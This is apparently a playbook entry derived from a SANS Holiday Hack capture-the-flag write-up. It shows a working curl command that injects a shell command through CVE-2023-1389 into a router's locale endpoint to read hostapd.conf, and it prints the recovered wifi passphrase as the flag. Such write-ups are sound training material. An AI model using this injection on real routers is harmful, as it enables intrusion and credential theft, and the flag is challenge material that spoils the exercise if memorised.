# DosisNetworkDown

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5DEFC5A04608D87E`
> Repository: silly-lily/CTF-Writeups
> Original path: 2025_SANS_Holiday_Hack/Act2/DosisNetworkDown/README.md
> Source: https://github.com/silly-lily/CTF-Writeups/blob/052e8f003ca8db06134b81e7b776fc086280b930/2025_SANS_Holiday_Hack/Act2/DosisNetworkDown/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2025 SANS Holiday Hack
**Difficulty:** 

## Description

Drop by JJ's 24-7 for a network rescue and help restore the holiday cheer. What is the WiFi password found in the router's config? Difficulty: 2 JJ* Hello! I'm JJ. I like rock, metal, and punk music. That's all I have to say about that. I accept BTC. Skeletor is my hero! Alright then. Those bloody gnomes 'ave proper messed about with the neighborhood's wifi - changed the admin password, probably mucked up all the settings, the lot. Now I can't get online and it's doing me 'ead in, innit? We own this router, so we're just takin' back what's ours, yeah? You reckon you can 'elp me 'ack past whatever chaos these little blighters left be'ind?

## Concept

Reproduce the documented solution for DosisNetworkDown and recover the flag.

## Objective

Reproduce the documented solution for DosisNetworkDown and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- CVE-2023-1389
- Answer

## Tools

curl

## Phases

### analysis: CVE-2023-1389

The router is vulnerable to CVE-2023-1389. Therefore can inject commands into the country form of the /cgi-bin/luci/;stok=/locale endpoint. Injecting the command cat etc/hostapd.conf will allow us to read the wifi configuration, including the admin password:

```bash
curl 'https://dosis-network-down.holidayhackchallenge.com/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(cat%20etc/hostapd.conf)'
OK

curl 'https://dosis-network-down.holidayhackchallenge.com/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(cat%20etc/hostapd.conf)'
# DOSIS-Link AX1800 Web Interface Configuration

interface=default_radio0
driver=nl80211
ssid=DOSIS-247_2.4G
hw_mode=g
channel=6
wmm_enabled=1
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=2
wpa_passphrase=SprinklesAndPackets2025!
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
country_code=US
ieee80211n=1
ht_capab=[HT40][SHORT-GI-20][SHORT-GI-40]
```

### analysis: Answer

SprinklesAndPackets2025! The admin password is the wpa_passphrase in the configuration: JJ* Brilliant work, that. Got me connection back and sent those gnomes packin' from the router. Now I can finally get back to streamin' some proper metal. BTC tips accepted, by the way.

```bash
wpa_passphrase=SprinklesAndPackets2025!
```

## Source

- Repository: `silly-lily/CTF-Writeups`
- Path: `2025_SANS_Holiday_Hack/Act2/DosisNetworkDown/README.md`
- Commit: `052e8f003ca8db06134b81e7b776fc086280b930`
- URL: https://github.com/silly-lily/CTF-Writeups/blob/052e8f003ca8db06134b81e7b776fc086280b930/2025_SANS_Holiday_Hack/Act2/DosisNetworkDown/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
